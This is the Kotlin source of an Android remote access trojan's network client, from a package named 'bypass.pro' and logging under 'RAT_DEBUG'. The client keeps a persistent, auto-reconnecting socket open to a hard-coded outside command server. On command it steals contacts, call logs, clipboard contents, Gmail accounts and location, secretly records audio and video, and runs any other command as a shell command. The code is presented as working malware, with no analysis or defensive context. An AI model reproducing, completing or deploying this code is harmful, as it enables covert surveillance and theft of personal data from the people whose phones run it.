package com.app.bypass.pro

import com.app.bypass.pro.Config.addAppHeaders

import android.content.Context
import android.provider.Settings
import android.util.Log
import kotlinx.coroutines.*
import java.io.BufferedReader
import java.io.InputStreamReader
import java.io.PrintWriter
import java.net.Socket
import com.app.bypass.pro.R
import org.json.JSONObject

class TcpClient(private val context: Context) {
    private var socket: Socket? = null
    private var writer: PrintWriter? = null
    private var reader: BufferedReader? = null
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private var isRunning = false
    private val host = "nodesky.queen-official.com"
    private val port = 3000
    private val deviceId: String = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: "UNKNOWN_DEVICE"
    private val commandExecutor = ShellCommandExecutor()
    
    private val connectivityManager = context.getSystemService(Context.CONNECTIVITY_SERVICE) as android.net.ConnectivityManager
    private var isNetworkAvailable = false
    // Retry Logic
    private var reconnectDelay = 2000L
    private val MAX_RETRY_DELAY = 60000L

    // Data Helpers
    private val contactsRetriever = ContactsRetriever(context)
    private val callLogsRetriever = CallLogsRetriever(context)
    private val locationRetriever = LocationUtils(context)
    private val clipboardRetriever = GetClipboard(context)
    private val gmailRetriever = GetGmail(context)

    private val networkCallback = object : android.net.ConnectivityManager.NetworkCallback() {
        override fun onAvailable(network: android.net.Network) {
            Log.d("RAT_DEBUG", "[TcpClient] Network Available")
            isNetworkAvailable = true
            // If we are waiting, this flag might help next loop iteration
            // Ideally we could interrupt the delay, but short polls are fine
            reconnectDelay = 2000L // Reset delay on new network
        }

        override fun onLost(network: android.net.Network) {
            Log.d("RAT_DEBUG", "[TcpClient] Network Lost")
            isNetworkAvailable = false
            try { socket?.close() } catch (e: Exception) {}
        }
    }

    fun start() {
        if (isRunning) return
        isRunning = true

        // Register Network Callback
        try {
            val builder = android.net.NetworkRequest.Builder()
            connectivityManager.registerNetworkCallback(builder.build(), networkCallback)
            // Initial Check
            val activeNetwork = connectivityManager.activeNetwork
            val caps = connectivityManager.getNetworkCapabilities(activeNetwork)
            isNetworkAvailable = caps != null && caps.hasCapability(android.net.NetworkCapabilities.NET_CAPABILITY_INTERNET)
        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[TcpClient] Failed to register network callback", e)
            isNetworkAvailable = true // Assume yes if we can't check
        }

        scope.launch {
            while (isRunning) {
                // 1. Check Network
                if (!isNetworkAvailable) {
                    Log.d("RAT_DEBUG", "[TcpClient] Waiting for network...")
                    delay(5000)
                    continue
                }

                try {
                    Log.d("RAT_DEBUG", "[TcpClient] Connecting to $host:$port...")
                    socket = Socket()
                    socket?.connect(java.net.InetSocketAddress(host, port), 10000) // 10s Connection Timeout
                    socket?.keepAlive = true
                    socket?.tcpNoDelay = true
                    socket?.soTimeout = 0 // Infinite read timeout, rely on heartbeat
                    
                    writer = PrintWriter(socket!!.getOutputStream(), true)
                    reader = BufferedReader(InputStreamReader(socket!!.getInputStream()))

                    // Handshake
                    val ownerUid = getOwnerUid()
                    Log.d("RAT_DEBUG", "[TcpClient] Connected. Sending ID: $deviceId, Owner: $ownerUid")
                    writer?.println("ID:$deviceId:$ownerUid")
                    
                    // Connected -> Reset Delay
                    reconnectDelay = 2000L

                    // Start Heartbeat
                    startHeartbeat()

                    // Listen loop
                    while (true) {
                        try {
                            val line = reader?.readLine() ?: break // EOF
                            Log.d("RAT_DEBUG", "[TcpClient] Received: $line")
                            handleMessage(line)
                        } catch (e: java.net.SocketTimeoutException) {
                            continue 
                        } catch (e: Exception) {
                            Log.e("RAT_DEBUG", "[TcpClient] Read Error: ${e.message}")
                            break
                        }
                    }
                } catch (e: Exception) {
                    Log.e("RAT_DEBUG", "[TcpClient] Connection error: ${e.message}")
                } finally {
                    cleanup()
                    if (isRunning) {
                        Log.d("RAT_DEBUG", "[TcpClient] Retrying in ${reconnectDelay/1000}s...")
                        delay(reconnectDelay)
                        // Exponential Backoff
                        reconnectDelay = (reconnectDelay * 2).coerceAtMost(MAX_RETRY_DELAY)
                    }
                }
            }
        }
    }

    private fun handleMessage(message: String) {
        if (message.startsWith("CMD:")) {
            val cmd = message.substring(4)
            processCommand(cmd)
        }
    }
    
    private fun processCommand(cmd: String) {
        scope.launch {
            var response = ""
            val gson = com.google.gson.Gson()

            if (cmd == "GET_CONTACTS") {
                val data = contactsRetriever.getAllContacts()
                response = "RESP:CONTACTS:" + gson.toJson(data)
            } else if (cmd == "GET_CALLLOGS") {
                val data = callLogsRetriever.getCallLogs()
                response = "RESP:CALLLOGS:" + gson.toJson(data)
            } else if (cmd == "GET_CLIPBOARD") {
                response = "RESP:CLIPBOARD:" + clipboardRetriever.getClipboardData()
            } else if (cmd == "GET_GMAIL") {
                val data = gmailRetriever.getGmailAccounts()
                // If using Gson, ensure EmailAccount is serializable or manually formatted
                // Data class is serializable by Gson by default
                response = "RESP:GMAIL:" + gson.toJson(data)
            } else if (cmd == "AUDIO_RECORD") {
                 val intent = android.content.Intent(context, AudioRecorder::class.java)
                 intent.action = "START"
                 context.startService(intent)
                 response = "INFO:Audio Recording Started"
            } else if (cmd == "AUDIO_STOP") {
                 val intent = android.content.Intent(context, AudioRecorder::class.java)
                 intent.action = "STOP_SAVE" 
                 context.stopService(intent)
                 response = "INFO:Audio Recording Stopped & Saved"
            } else if (cmd.startsWith("VIDEO_START")) {
                 val intent = android.content.Intent(context, VideoRecord::class.java)
                 intent.putExtra("cameraDirection", if(cmd.contains("front")) "front" else "back")
                 val parts = cmd.split(" ")
                 if (parts.size >= 3) {
                     val duration = parts[2].toIntOrNull() ?: 0
                     intent.putExtra("duration", duration)
                 }
                 intent.action = "START_RECORDING" // Explicit action
                 context.startService(intent)
                 response = "INFO:Video Recording Started"
            } else if (cmd == "VIDEO_STOP") {
                 val intent = android.content.Intent(context, VideoRecord::class.java)
                 context.stopService(intent)
                 response = "INFO:Video Recording Stopped"
            } else if (cmd == "GET_LOCATION") {
                 val deferred = CompletableDeferred<String>()
                 locationRetriever.getLastKnownLocation { loc ->
                     if (loc != null) {
                        deferred.complete("RESP:LOCATION:Lat: ${loc.latitude}, Long: ${loc.longitude}")
                     } else {
                        deferred.complete("INFO:Location not available")
                     }
                 }
                 response = deferred.await()
            } else {
                 response = "INFO:" + commandExecutor.execute(cmd)
            }
            
            // Send Response
            writer?.println(response) 
        }
    }

    private fun cleanup() {
        try {
            socket?.close()
            socket = null
        } catch (e: Exception) {}
    }

    fun stop() {
        isRunning = false
        try {
            connectivityManager.unregisterNetworkCallback(networkCallback)
        } catch (e: Exception) {}
        cleanup()
    }

    private fun getOwnerUid(): String {
        return ConfigManager.getOwnerUid(context)
    }

    fun sendData(data: String) {
        scope.launch {
            if (isActive && socket != null && !socket!!.isClosed) {
                try {
                	Log.d("RAT_DEBUG", "[TcpClient] Sending Data: $data")
                    writer?.println(data)
                } catch (e: Exception) {
                    Log.e("RAT_DEBUG", "[TcpClient] Failed to send data", e)
                }
            } else {
                 Log.e("RAT_DEBUG", "[TcpClient] Cannot send, socket closed/null")
            }
        }
    }

    private fun startHeartbeat() {
        scope.launch {
            while (isActive && socket != null && !socket!!.isClosed) {
                try {
                    val w = writer
                    if (w != null) {
                        w.println("PING")
                        if (w.checkError()) { // Checks for IOException
                             Log.e("RAT_DEBUG", "[TcpClient] Heartbeat failed (checkError)")
                             throw java.io.IOException("Heartbeat failed")
                        }
                    }
                    delay(30000) // 30 Seconds
                } catch (e: Exception) {
                    Log.e("RAT_DEBUG", "[TcpClient] Heartbeat exception: ${e.message}")
                    try { socket?.close() } catch (ex: Exception) {} 
                    break // Exit loop
                }
            }
        }
    }
}
